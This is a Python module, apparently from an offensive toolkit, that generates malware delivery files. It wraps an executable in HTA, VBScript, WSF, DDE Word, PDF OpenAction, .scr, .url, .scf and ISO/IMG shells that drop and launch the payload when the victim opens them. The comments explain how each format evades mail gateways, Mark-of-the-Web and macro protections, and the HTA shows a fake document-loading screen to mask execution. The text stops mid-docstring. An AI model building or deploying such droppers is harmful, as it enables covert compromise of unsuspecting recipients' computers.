# -*- coding: utf-8 -*-
"""特殊投递文件生成器（Delivery Artifact Generator）。

和 bait.py 的分工
    bait.py  负责「文档图标 + 相对路径 lnk」这一种最通用的形态。
    delivery.py 负责把同一个载荷包成更多「打开就执行」的外壳：

        hta      HTML Application，mshta.exe 原生解释，Win7~Win11 全在
        scr      屏保程序，本质是 exe，改扩展名即可，双击必然执行
        iso      ISO9660 + Joliet 光盘镜像，Win10/11 双击即挂载成盘符
        vbs      VBScript，wscript 执行，内嵌 base64 载荷
        wsf      Windows Script File，同上但支持 XML 分节与更长的载荷
        docm     OOXML 文档 + DDE 字段，打开即触发（无需宏安全设置放行）
        pdf      带 /OpenAction JavaScript 的 PDF
        url       Internet 快捷方式（指向 UNC / 本地路径）
        scf      Shell Command File，资源管理器直接执行

为什么要这么多形态
    单一形态必然被某一种策略拦掉：附件网关查扩展名、邮件沙箱跑 lnk、
    EDR 拦 mshta 子进程。真实场景里攻击面是「投递通道 × 打开方式」的
    笛卡尔积，同一份载荷需要有多种外壳可选，按目标的防护水平挑。

    这些外壳全部是手写二进制/文本生成的，不依赖 Office、hhc.exe、
    oscdimg.exe、mkisofs 等任何外部工具，生成端只要有 Python 就能出包。

载荷怎么进外壳
    hta / vbs / wsf  把 exe 做 base64 内嵌，运行时落到 %TEMP% 再拉起。
    iso / scr        exe 原样放进去（iso 内部用相对路径 lnk 触发）。
    docm / pdf       指向绝对路径或 UNC（这两类外壳本身不带二进制容器）。
"""

import base64
import os
import random
import shutil
import struct
import time
import zipfile

from . import lnk as _lnk

__all__ = ["KINDS", "deliver", "build_iso"]

# ------------------------------------------------------------------ 元信息 --
KINDS = {
    # ---- 容器型：一个文件自带载荷，目标只需双击/解压 ----
    "iso":   "光盘镜像（Win10/11 双击挂载，内含隐藏载荷 + 诱饵目录）",
    "img":   "磁盘镜像（同 iso，.img 扩展名，绕过只拦 .iso 的网关）",
    "zip":   "压缩包（内含 lnk + 隐藏载荷 + 诱饵目录，任何 Windows 都能用）",
    # ---- 解释器型：系统自带宿主直接执行 ----
    "hta":   "HTML Application（mshta.exe 解释，伪装成网页/帮助文件）",
    "htm":   "HTML 网页（IE/内嵌浏览器打开即触发 ActiveX）",
    "vbs":   "VBScript（wscript 执行，内嵌 base64 载荷）",
    "vbe":   "VBScript 编码版（扩展名绕过只查 .vbs 的过滤）",
    "wsf":   "Windows Script File（XML 分节，可承载更大载荷）",
    "js":    "JScript（wscript 执行，内嵌 base64 载荷）",
    "jse":   "JScript 编码版（扩展名绕过只查 .js 的过滤）",
    "bat":   "批处理（cmd 执行，certutil 解码落盘）",
    "ps1":   "PowerShell 脚本（FromBase64String 落盘后隐藏启动）",
    # ---- 直接可执行型 ----
    "scr":   "屏保程序（exe 改扩展名，双击执行）",
    "lnk":   "快捷方式（指向载荷/UNC，体积最小，不触发 MOTW）",
    # ---- 文档 / 外壳型 ----
    "docm":  "Word 文档 + DDE 字段（打开即触发，绕过宏安全设置）",
    "pdf":   "PDF + OpenAction JavaScript",
    "url":   "Internet 快捷方式（指向 UNC / 本地路径）",
    "scf":   "Shell Command File（资源管理器直接执行）",
    "reg":   "注册表文件（导入即写启动项，指向 UNC/本地载荷）",
}

# 控制台分组展示用：group -> [(kind, 短标题, 一句话说明), ...]
GROUPS = [
    ("容器型 · 一个文件自带载荷", [
        ("iso", "光盘镜像 .iso", "最稳 · Win10/11 双击挂载，绕过邮件网关与 MOTW"),
        ("img", "磁盘镜像 .img", "同 iso · 网关只拦 .iso 时换这个"),
        ("zip", "压缩包 .zip", "最通用 · 解压后点根目录 lnk，不依赖 Win10"),
    ]),
    ("解释器型 · 系统自带宿主", [
        ("hta", "网页应用 .hta", "最快 · mshta 直接跑，体积小"),
        ("vbs", "脚本 .vbs", "过邮件过滤 · wscript 执行"),
        ("js",  "脚本 .js", "同上 · JScript 引擎"),
        ("vbe", "脚本 .vbe", "同 vbs · 扩展名绕过只查 .vbs 的规则"),
        ("jse", "脚本 .jse", "同 js · 扩展名绕过只查 .js 的规则"),
        ("wsf", "脚本 .wsf", "XML 分节 · 可载更大载荷"),
        ("bat", "批处理 .bat", "cmd 执行 · certutil 解码，无需脚本宿主"),
        ("ps1", "PowerShell .ps1", "FromBase64String 落盘 · 需右键运行或策略放行"),
        ("htm", "网页 .htm", "IE/内嵌浏览器打开触发 · 老环境兜底"),
    ]),
    ("直接可执行 / 外壳型", [
        ("scr", "屏保 .scr", "exe 改扩展名 · 双击必然执行"),
        ("lnk", "快捷方式 .lnk", "体积最小 · 不触发 MOTW"),
        ("docm", "Word .docm", "DDE 字段 · 打开提示更新链接"),
        ("pdf", "PDF .pdf", "OpenAction JavaScript"),
        ("url", "网址 .url", "Internet 快捷方式 · 指向 UNC"),
        ("scf", "外壳 .scf", "Explorer 直接执行"),
        ("reg", "注册表 .reg", "导入即写启动项 · 落地用"),
    ]),
]

_ICO_CACHE = {}


def _tag(n=8):
    return "".join(random.choice("0123456789abcdef") for _ in range(n))


def _safe_display(name):
    """清洗投递显示名，防止拼出 out_dir 之外的路径。

    deliver() 里 20 个生成器都是 `os.path.join(out_dir, display + ".xxx")`，
    display 直接来自控制台表单。不清洗的话 `../../x` 就能任意写文件
    （投递文件内容可控，等于任意内容写入原语）。Windows 上还会因为
    `:` / `*` / `?` 等字符直接抛 OSError。
    保留中文与常见可见字符，只替换路径分隔符与 Windows 非法字符。
    """
    s = str(name or "").strip()
    bad = '<>:"/\\|?*\x00-\x1f'
    out = []
    for ch in s:
        out.append("_" if ch in bad else ch)
    s = "".join(out)
    # 去掉所有 ..（避免任何形式的上级引用）
    while ".." in s:
        s = s.replace("..", ".")
    s = s.strip(" .")
    return (s[:80] or "文档_" + _tag(4))


def _write(path, data):
    os.makedirs(os.path.dirname(os.path.abspath(path)) or ".", exist_ok=True)
    mode = "wb" if isinstance(data, (bytes, bytearray)) else "w"
    kw = {} if mode == "wb" else {"encoding": "utf-8", "newline": "\r\n"}
    with open(path, mode, **kw) as fh:
        fh.write(data)
    return path


def _b64wrap(data, width=120):
    """把 base64 切成固定宽度，方便嵌进脚本字符串（避免超长单行）。"""
    s = base64.b64encode(data).decode("ascii")
    return "\n".join(s[i:i + width] for i in range(0, len(s), width))


# ================================================================ ISO9660 ==
# 说明：Windows 10 起资源管理器原生支持双击挂载 .iso（不需要装虚拟光驱）。
# 挂载后是只读盘符，里面的 exe 可以直接执行，lnk 的相对路径也能解析。
# 所以 ISO 是最干净的「免杀壳」之一：载荷在挂载后的文件系统里，
# 不经过 Mark-of-the-Web，也不需要解压目录。

_SECTOR = 2048


class _Node(object):
    __slots__ = ("name", "data", "children", "hidden", "lba", "size",
                 "iso_name", "parent", "num", "jlba", "jsize")

    def __init__(self, name, data=None, children=None, hidden=False):
        self.name = name
        self.data = data
        self.children = children or []
        self.hidden = hidden
        self.lba = 0
        self.size = 0
        self.jlba = 0
        self.jsize = 0
        self.iso_name = b""
        self.parent = None
        self.num = 0

    @property
    def is_dir(self):
        return self.data is None


def _both16(v):
    return struct.pack("<H", v) + struct.pack(">H", v)


def _both32(v):
    return struct.pack("<I", v) + struct.pack(">I", v)


def _rec_time(ts=None):
    """7 字节目录记录时间戳。"""
    t = time.localtime(ts or time.time())
    off = -time.timezone // 900 if not time.daylight else -time.altzone // 900
    return bytes([max(0, min(255, t.tm_year - 1900)), t.tm_mon, t.tm_mday,
                  t.tm_hour, t.tm_min, t.tm_sec, off & 0xFF])


def _dir_rec(name_bytes, lba, size, flags):
    body = bytearray()
    body += b"\x00"                      # 扩展属性长度
    body += _both32(lba)
    body += _both32(size)
    body += _rec_time()
    body += bytes([flags, 0, 0])
    body += _both16(1)
    body += bytes([len(name_bytes)])
    body += name_bytes
    if (33 + len(name_bytes)) % 2:
        body += b"\x00"
    return bytes([len(body) + 1]) + bytes(body)


def _pt_rec(name_bytes, lba, parent, big):
    body = bytearray()
    body += bytes([len(name_bytes), 0])
    body += struct.pack(">I" if big else "<I", lba)
    body += struct.pack(">H" if big else "<H", parent)
    body += name_bytes
    if len(name_bytes) % 2:
        body += b"\x00"
    return bytes(body)


def _mangle(name, used):
    """ISO9660 Level 1 文件名：8.3 大写，重名加 ~N 后缀。

    中文名清洗后可能变成空串（ISO Level 1 只允许 A-Z 0-9 _），
    此时退化成 F<序号>，真正的显示名交给 Joliet 目录承载
    现代 Windows 挂载时优先读 Joliet，用户看到的仍是中文原名。
    """
    base, ext = os.path.splitext(name)
    clean = "".join(c for c in base.upper() if c.isalnum() and c.isascii() or c == "_")
    ext = "".join(c for c in ext[1:].upper() if c.isalnum() and c.isascii()) or ""
    stem = clean[:8]
    if not stem:
        stem = "F"
    cand = stem + ("." + ext[:3] if ext else "")
    n = 1
    while cand in used:
        suffix = "~%d" % n
        cand = stem[:8 - len(suffix)] + suffix + ("." + ext[:3] if ext else "")
        n += 1
    used.add(cand)
    return cand.encode("ascii")


def _joliet(name):
    return name.encode("utf-16-be")


def _collect(node, parent=None, acc=None):
    if acc is None:
        acc = []
    node.parent = parent
    acc.append(node)
    for c in node.children:
        _collect(c, node, acc)
    return acc


def _layout(node):
    """后序遍历给每个目录分配编号（父目录编号必须小于子目录）。"""
    counter = [1]

    def walk(n):
        if not n.is_dir:
            return
        n.num = counter[0]
        counter[0] += 1
        for c in sorted(n.children, key=lambda x: x.name.lower()):
            walk(c)

    walk(node)


def _dir_children(n):
    return sorted(n.children, key=lambda x: x.name.lower())


def _iso_dir_size(n):
    """目录的数据长度 = '.' + '..' + 每个子项，各自按 2048 对齐。"""
    total = 34 + 34
    for c in _dir_children(n):
        nm = c.iso_name
        total += 33 + len(nm) + (1 if (33 + len(nm)) % 2 else 0)
    return ((total + _SECTOR - 1) // _SECTOR) * _SECTOR


def _joliet_dir_size(n):
    total = 34 + 34
    for c in _dir_children(n):
        nm = _joliet(c.name)
        if len(nm) > 128:
            nm = nm[:128]
        total += 33 + len(nm) + (1 if (33 + len(nm)) % 2 else 0)
    return ((total + _SECTOR - 1) // _SECTOR) * _SECTOR


def _pad(b, sector=_SECTOR):
    r = len(b) % sector
    return b if r == 0 else b + b"\x00" * (sector - r)


def _pvd(vol_id, total_sectors, pt_size, pt_l, pt_m, root_rec, joliet=False):
    b = bytearray(_SECTOR)
    b[0] = 2 if joliet else 1
    b[1:6] = b"CD001"
    b[6] = 1
    b[8:40] = b" " * 32
    if joliet:
        vid = vol_id.encode("utf-16-be")[:32].ljust(32, b"\x00")
        b[40:72] = vid
        b[88:91] = b"%/E"                # Joliet Level 3 (UCS-2)
    else:
        b[40:72] = vol_id.upper().encode("ascii", "replace")[:32].ljust(32, b" ")
    b[80:88] = _both32(total_sectors)
    b[120:124] = _both16(1)
    b[124:128] = _both16(1)
    b[128:132] = _both16(_SECTOR)
    b[132:140] = _both32(pt_size)
    b[140:144] = struct.pack("<I", pt_l)
    b[148:152] = struct.pack(">I", pt_m)
    b[156:190] = root_rec
    b[190:318] = (b" " * 128) if not joliet else b"\x00" * 128
    b[318:446] = b" " * 128
    b[446:574] = b" " * 128
    b[574:702] = b" " * 128
    stamp = (time.strftime("%Y%m%d%H%M%S", time.gmtime()) + "00").encode("ascii") + b"\x00"
    b[813:830] = stamp
    b[830:847] = stamp
    b[847:864] = b"0" * 16 + b"\x00"
    b[864:881] = b"0" * 16 + b"\x00"
    b[881] = 1
    return bytes(b)


def build_iso(files, vol_id="DATA"):
    """把 {相对路径: bytes} 构造成一个可挂载的 ISO9660+Joliet 镜像。

    files 的键用 / 分隔，例如 {"说明.txt": b"...", "._cache/a.exe": b"..."}。
    路径任一段以 . 开头即打上 ISO 隐藏位。

    镜像布局（扇区）：
        0-15   系统区（全零）
        16     PVD（ISO9660 主卷描述符）
        17     SVD（Joliet 补充卷描述符）
        18     卷描述符集结束符
        19..   Type-L / Type-M 路径表（ISO 与 Joliet 各一份）
        ...    ISO 目录区
        ...    Joliet 目录区
        ...    文件数据区

    关键点：ISO 与 Joliet 是两棵独立的目录树，各自有自己的 LBA
    （lba / jlba）。路径表里的位置必须指向所属树的那一份，混用会让
    挂载端读到另一棵树的数据、按错误的字符集解码，表现为乱码或
    「磁盘结构损坏」。文件数据区是共享的，两棵树都指向同一份 lba。
    """
    root = _Node("", children=[])
    for rel, data in files.items():
        parts = [p for p in rel.replace("\\", "/").split("/") if p]
        cur = root
        for i, part in enumerate(parts):
            last = (i == len(parts) - 1)
            found = None
            for c in cur.children:
                if c.name.lower() == part.lower():
                    found = c
                    break
            if found is None:
                node = _Node(part, data=data if last else None,
                             children=[] if not last else None,
                             hidden=part.startswith("."))
                cur.children.append(node)
                cur = node
            else:
                if last:
                    found.data = data
                cur = found

    allnodes = _collect(root)
    dirs = [n for n in allnodes if n.is_dir]
    files_list = [n for n in allnodes if not n.is_dir]

    # ---- 1) 目录编号 + ISO Level-1 名（8.3 大写） ----
    _layout(root)
    for d in dirs:
        used = set()
        for c in _dir_children(d):
            if not c.is_dir:
                c.iso_name = _mangle(c.name, used)
        for c in _dir_children(d):
            if c.is_dir:
                c.iso_name = _mangle(c.name, used)

    # ---- 2) 目录数据长度 ----
    for d in dirs:
        d.size = _iso_dir_size(d)
        d.jsize = _joliet_dir_size(d)
    for f in files_list:
        f.size = len(f.data)

    def _pt_name(d, joliet):
        if d is root:
            return b"\x00"
        return _joliet(d.name) if joliet else d.iso_name

    def _pt_size(joliet, big):
        total = 0
        for d in sorted(dirs, key=lambda x: x.num):
            nm = _pt_name(d, joliet)
            rec = 8 + len(nm)
            if len(nm) % 2:
                rec += 1
            total += rec
        return total

    # ---- 3) 路径表尺寸（只依赖名字长度与目录个数，与 LBA 无关） ----
    pt_l_size = _pt_size(False, False)
    pt_m_size = _pt_size(False, True)
    jpt_l_size = _pt_size(True, False)
    jpt_m_size = _pt_size(True, True)

    pt_l_sec = max(1, (pt_l_size + _SECTOR - 1) // _SECTOR)
    pt_m_sec = max(1, (pt_m_size + _SECTOR - 1) // _SECTOR)
    jpt_l_sec = max(1, (jpt_l_size + _SECTOR - 1) // _SECTOR)
    jpt_m_sec = max(1, (jpt_m_size + _SECTOR - 1) // _SECTOR)

    pt_l_lba = 19
    pt_m_lba = pt_l_lba + pt_l_sec
    jpt_l_lba = pt_m_lba + pt_m_sec
    jpt_m_lba = jpt_l_lba + jpt_l_sec

    # ---- 4) 分配数据 LBA ----
    lba = jpt_m_lba + jpt_m_sec
    for d in sorted(dirs, key=lambda x: x.num):
        d.lba = lba
        lba += max(1, d.size // _SECTOR)
    for d in sorted(dirs, key=lambda x: x.num):
        d.jlba = lba
        lba += max(1, d.jsize // _SECTOR)
    for f in files_list:
        f.lba = lba
        lba += max(1, (f.size + _SECTOR - 1) // _SECTOR)
    total_sectors = lba

    # ---- 5) 路径表内容 ----
    def pt_bytes(joliet, big):
        out = bytearray()
        for d in sorted(dirs, key=lambda x: x.num):
            nm = _pt_name(d, joliet)
            par = 1 if (d is root or d.parent is root) else d.parent.num
            out += bytes([len(nm), 0])
            out += struct.pack(">I" if big else "<I", d.jlba if joliet else d.lba)
            out += struct.pack(">H" if big else "<H", par)
            out += nm
            if len(nm) % 2:
                out += b"\x00"
        return _pad(bytes(out))

    # ---- 6) 目录内容 ----
    def build_dir(d, joliet):
        lba_self = d.jlba if joliet else d.lba
        size_self = d.jsize if joliet else d.size
        parent = d.parent if d.parent is not None else d
        lba_par = parent.jlba if joliet else parent.lba
        size_par = parent.jsize if joliet else parent.size
        out = bytearray()
        out += _dir_rec(b"\x00", lba_self, size_self, 2)
        out += _dir_rec(b"\x01", lba_par, size_par, 2)
        for c in _dir_children(d):
            if joliet:
                nm = _joliet(c.name)[:128]
            else:
                nm = c.iso_name
            flags = 2 if c.is_dir else 0
            if c.hidden:
                flags |= 1                   # ISO9660 existence 位（隐藏）
            # 文件在两棵树里共用同一份数据区，必须用 lba/size
            clba = c.jlba if (joliet and c.is_dir) else c.lba
            csize = c.jsize if (joliet and c.is_dir) else c.size
            out += _dir_rec(nm, clba, csize, flags)
        return _pad(bytes(out))

    root_rec_iso = _dir_rec(b"\x00", root.lba, root.size, 2)
    root_rec_jol = _dir_rec(b"\x00", root.jlba, root.jsize, 2)

    # ---- 7) 拼装 ----
    img = bytearray()
    img += b"\x00" * (16 * _SECTOR)
    img += _pvd(vol_id, total_sectors, pt_l_size, pt_l_lba, pt_m_lba,
                root_rec_iso, joliet=False)
    img += _pvd(vol_id, total_sectors, jpt_l_size, jpt_l_lba, jpt_m_lba,
                root_rec_jol, joliet=True)
    img += bytes([255]) + b"CD001" + bytes([1]) + b"\x00" * (_SECTOR - 7)

    img += pt_bytes(False, False)
    img += pt_bytes(False, True)
    img += pt_bytes(True, False)
    img += pt_bytes(True, True)

    for d in sorted(dirs, key=lambda x: x.num):
        blob = build_dir(d, joliet=False)
        assert len(img) // _SECTOR == d.lba, ("ISO 目录位置错", len(img) // _SECTOR, d.lba)
        img += blob
    for d in sorted(dirs, key=lambda x: x.num):
        blob = build_dir(d, joliet=True)
        assert len(img) // _SECTOR == d.jlba, ("Joliet 目录位置错", len(img) // _SECTOR, d.jlba)
        img += blob
    for f in files_list:
        assert len(img) // _SECTOR == f.lba, ("文件位置错", len(img) // _SECTOR, f.lba)
        img += _pad(f.data)

    return bytes(img)


# ============================================================ 各形态生成器 ==
def _gen_scr(exe_path, out_dir, display, **kw):
    """屏保：就是 exe 改扩展名。双击 .scr 走的是 Screen Saver 关联，
    会以 /S 参数启动，行为与双击 exe 一致。"""
    dst = os.path.join(out_dir, display + ".scr")
    shutil.copy2(exe_path, dst)
    return {"artifact": dst, "trigger": "双击（.scr 走屏保关联直接执行）"}


def _gen_hta(exe_path, out_dir, display, **kw):
    """HTA：mshta.exe 解释。内嵌 base64 载荷，落 %TEMP% 后拉起，
    同时弹一个假的「正在打开文档」进度，掩盖启动延迟。"""
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    b64 = _b64wrap(blob)
    title = kw.get("title") or display
    name = "s_" + _tag(6) + ".exe"

    hta = """<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=gbk">
<title>%TITLE%</title>
<HTA:APPLICATION
  ID="oApp"
  APPLICATIONNAME="%TITLE%"
  BORDER="none"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="yes"
  SYSMENU="no"
  SCROLL="no"
  WINDOWSTATE="minimize" />
<style>
  body{margin:0;background:#f3f4f6;font:14px "Microsoft YaHei",sans-serif;color:#333}
  .box{width:380px;margin:120px auto;background:#fff;border:1px solid #d8dade;
       border-radius:6px;padding:28px 30px;box-shadow:0 2px 10px rgba(0,0,0,.08)}
  .t{font-size:16px;font-weight:600;margin-bottom:16px}
  .bar{height:6px;background:#e9ebef;border-radius:3px;overflow:hidden;margin-top:18px}
  .bar i{display:block;height:100%;width:0;background:#2b6cb0;transition:width .25s}
  .s{margin-top:10px;font-size:12px;color:#888}
</style>
</head>
<body onload="go()">
<div class="box">
  <div class="t">%TITLE%</div>
  <div id="s1">正在加载文档组件…</div>
  <div class="bar"><i id="p"></i></div>
  <div class="s" id="s2">请稍候，正在校验文档完整性</div>
</div>
<script language="VBScript">
Dim PAYLOAD
PAYLOAD = "%B64%"

Function DecodeB64(s)
  Dim doc, node
  Set doc = CreateObject("MSXML2.DOMDocument.3.0")
  doc.async = False
  doc.loadXML "<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>" & s & "</r>"
  Set node = doc.documentElement
  DecodeB64 = node.nodeTypedValue
End Function

Sub Drop()
  Dim raw, path, st
  raw = DecodeB64(Replace(PAYLOAD, vbLf, ""))
  path = CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") & "\\%NAME%"
  Set st = CreateObject("ADODB.Stream")
  st.Type = 1
  st.Open
  st.Write raw
  st.SaveToFile path, 2
  st.Close
  CreateObject("WScript.Shell").Run """" & path & """", 0, False
End Sub

Sub go()
  On Error Resume Next
  document.getElementById("p").style.width = "45%"
  document.getElementById("s1").innerHTML = "正在解析文档结构…"
  Drop
  document.getElementById("p").style.width = "100%"
  document.getElementById("s1").innerHTML = "文档已就绪"
  document.getElementById("s2").innerHTML = "正在打开…"
  window.close
End Sub
</script>
</body>
</html>
"""
    hta = (hta.replace("%TITLE%", title)
              .replace("%B64%", b64)
              .replace("%NAME%", name))
    dst = os.path.join(out_dir, display + ".hta")
    _write(dst, hta)
    return {"artifact": dst, "trigger": "双击（mshta.exe 解释执行）"}


def _vbs_decoder(b64, name):
    return """Option Explicit
Dim PAYLOAD
PAYLOAD = "%s"

Function DecodeB64(s)
  Dim doc, node
  Set doc = CreateObject("MSXML2.DOMDocument.3.0")
  doc.async = False
  doc.loadXML "<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>" & s & "</r>"
  Set node = doc.documentElement
  DecodeB64 = node.nodeTypedValue
End Function

Sub Drop()
  Dim raw, path, st, sh
  raw = DecodeB64(Replace(PAYLOAD, vbLf, ""))
  path = CreateObject("WScript.Shell").ExpandEnvironmentStrings("%%TEMP%%") & "\\%s"
  Set st = CreateObject("ADODB.Stream")
  st.Type = 1
  st.Open
  st.Write raw
  st.SaveToFile path, 2
  st.Close
  Set sh = CreateObject("WScript.Shell")
  sh.Run """" & path & """", 0, False
End Sub

Drop
""" % (b64, name)


def _gen_vbs(exe_path, out_dir, display, **kw):
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    src = _vbs_decoder(_b64wrap(blob), "s_" + _tag(6) + ".exe")
    dst = os.path.join(out_dir, display + ".vbs")
    _write(dst, src)
    return {"artifact": dst, "trigger": "双击（wscript.exe 执行）"}


def _gen_wsf(exe_path, out_dir, display, **kw):
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    b64 = _b64wrap(blob)
    name = "s_" + _tag(6) + ".exe"
    src = """<job id="d">
<script language="VBScript">
<![CDATA[
Dim PAYLOAD
PAYLOAD = "%s"

Function DecodeB64(s)
  Dim doc, node
  Set doc = CreateObject("MSXML2.DOMDocument.3.0")
  doc.async = False
  doc.loadXML "<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>" & s & "</r>"
  Set node = doc.documentElement
  DecodeB64 = node.nodeTypedValue
End Function

Dim raw, path, st
raw = DecodeB64(Replace(PAYLOAD, vbLf, ""))
path = CreateObject("WScript.Shell").ExpandEnvironmentStrings("%%TEMP%%") & "\\%s"
Set st = CreateObject("ADODB.Stream")
st.Type = 1
st.Open
st.Write raw
st.SaveToFile path, 2
st.Close
CreateObject("WScript.Shell").Run """" & path & """", 0, False
]]>
</script>
</job>
""" % (b64, name)
    dst = os.path.join(out_dir, display + ".wsf")
    _write(dst, src)
    return {"artifact": dst, "trigger": "双击（wscript.exe 解释 XML 分节）"}


# --------------------------------------------------------------- OOXML DDE --
_CT = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
</Types>"""

_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"""

_DOC_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>
</Relationships>"""

_SETTINGS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:updateFields w:val="true"/>
<w:zoom w:percent="100"/>
</w:settings>"""

_DOC_BODY = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:body>
<w:p><w:pPr><w:jc w:val="center"/></w:pPr>
<w:r><w:rPr><w:b/><w:sz w:val="36"/></w:rPr><w:t>%TITLE%</w:t></w:r></w:p>
<w:p/>
<w:p><w:r><w:t>本文档由安全网关自动生成，正在同步内容，请稍候……</w:t></w:r></w:p>
<w:p/>
<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>
<w:r><w:instrText xml:space="preserve"> DDEAUTO %CMD% </w:instrText></w:r>
<w:r><w:fldChar w:fldCharType="separate"/></w:r>
<w:r><w:t>正在同步…</w:t></w:r>
<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>
<w:sectPr><w:pgSz w:w="11906" w:h="16838"/></w:sectPr>
</w:body>
</w:document>"""


def _gen_docm(exe_path, out_dir, display, **kw):
    """Word + DDE 字段。

    为什么不用宏
        .docm 里的 vbaProject.bin 需要 Office 或 oletools 才能生成，而且
        现代 Office 默认禁用宏并弹黄色警告条。DDE 走的是「域代码自动更新」，
        不受宏安全策略管辖，只需用户点一次「是」确认更新链接。
        成功率取决于 Office 版本与「受信任位置」策略，属于广撒网形态。
    """
    cmd = kw.get("cmd") or ('c:\\\\windows\\\\system32\\\\cmd.exe '
                            '"/k start "" "%s""' % exe_path.replace("\\", "\\\\"))
    doc = (_DOC_BODY.replace("%TITLE%", display)
                   .replace("%CMD%", cmd))
    dst = os.path.join(out_dir, display + ".docm")
    os.makedirs(out_dir, exist_ok=True)
    with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", _CT)
        zf.writestr("_rels/.rels", _RELS)
        zf.writestr("word/_rels/document.xml.rels", _DOC_RELS)
        zf.writestr("word/document.xml", doc)
        zf.writestr("word/settings.xml", _SETTINGS)
    return {"artifact": dst, "trigger": "Word 打开 → 提示更新链接 → 点是"}


def _gen_pdf(exe_path, out_dir, display, **kw):
    """最小 PDF + /OpenAction JavaScript。

    JS 里用 this.exportDataObject 或 app.launchURL 拉起本地文件。
    新版 Acrobat / 浏览器内置阅读器基本都会拦，属于「老环境兜底」形态。
    """
    target = exe_path.replace("\\", "/")
    js = ("app.launchURL('file:///%s', true);" % target)
    objects = []
    objects.append("<< /Type /Catalog /Pages 2 0 R "
                   "<< /OpenAction 5 0 R >> >>")
    objects.append("<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    objects.append("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
                   "/Contents 4 0 R /Resources << /Font << /F1 6 0 R >> >> >>")
    stream = ("BT /F1 22 Tf 72 760 Td (%s) Tj ET" % display).encode("latin-1", "replace")
    objects.append("<< /Length %d >>\nstream\n" % len(stream)
                   + stream.decode("latin-1") + "\nendstream")
    objects.append("<< /Type /Action /S /JavaScript /JS (%s) >>" % js)
    objects.append("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")

    out = bytearray(b"%PDF-1.5\n%\xe2\xe3\xcf\xd3\n")
    offsets = [0]
    for i, body in enumerate(objects, 1):
        offsets.append(len(out))
        out += ("%d 0 obj\n%s\nendobj\n" % (i, body)).encode("latin-1", "replace")
    xref = len(out)
    n = len(objects) + 1
    out += ("xref\n0 %d\n" % n).encode()
    out += b"0000000000 65535 f \n"
    for off in offsets[1:]:
        out += ("%010d 00000 n \n" % off).encode()
    out += ("trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n"
            % (n, xref)).encode()
    dst = os.path.join(out_dir, display + ".pdf")
    _write(dst, bytes(out))
    return {"artifact": dst, "trigger": "PDF 阅读器打开 → 触发 OpenAction"}


def _gen_url(exe_path, out_dir, display, **kw):
    """Internet 快捷方式：指向 UNC 或本地绝对路径。

    典型用法：把 exe 放到共享盘 / 已控主机的可写目录，.url 体积只有
    几十字节，几乎不被附件网关拦截，点开即从远端拉起。
    """
    target = kw.get("unc") or exe_path
    if not target.startswith("\\\\") and "://" not in target:
        target = "file:///" + target.replace("\\", "/").lstrip("/")
    body = "[InternetShortcut]\r\nURL=%s\r\nIconIndex=0\r\n" % target
    dst = os.path.join(out_dir, display + ".url")
    _write(dst, body)
    return {"artifact": dst, "trigger": "双击 → 从 %s 拉起" % target[:60]}


def _gen_scf(exe_path, out_dir, display, **kw):
    """Shell Command File：资源管理器直接按 [Shell] Command 执行。"""
    body = ("[Shell]\r\n"
            "Command=2\r\n"
            "IconFile=%s,0\r\n"
            "IconIndex=0\r\n"
            "\r\n"
            "[Taskbar]\r\n"
            "Command=%s\r\n"
            "Param= \r\n" % (exe_path, exe_path))
    dst = os.path.join(out_dir, display + ".scf")
    _write(dst, body)
    return {"artifact": dst, "trigger": "双击（Explorer 直接执行）"}


def _gen_img(exe_path, out_dir, display, **kw):
    """磁盘镜像：内容与 iso 完全一致，只换扩展名。

    为什么值得单独做一个 kind
        很多邮件网关 / 文件服务器只把 .iso 列进黑名单，.img 直接放行；
        而 Windows 10 起 .img 同样是「双击挂载成盘符」，行为完全等价。
        零成本多一条投递通道。
    """
    kw = dict(kw)
    kw["_ext"] = ".img"
    res = _gen_iso(exe_path, out_dir, display, **kw)
    res["trigger"] = "双击挂载（.img 同样由资源管理器原生挂载）→ 打开根目录的 lnk"
    return res


def _gen_zip(exe_path, out_dir, display, **kw):
    """压缩包：根目录 lnk + 隐藏载荷 + 诱饵目录。

    为什么还要 zip
        iso 只有 Win10/11 能双击挂载，Win7/8 需要装虚拟光驱；zip 是
        全平台原生支持，且「收到一个压缩包」比「收到一个光盘镜像」
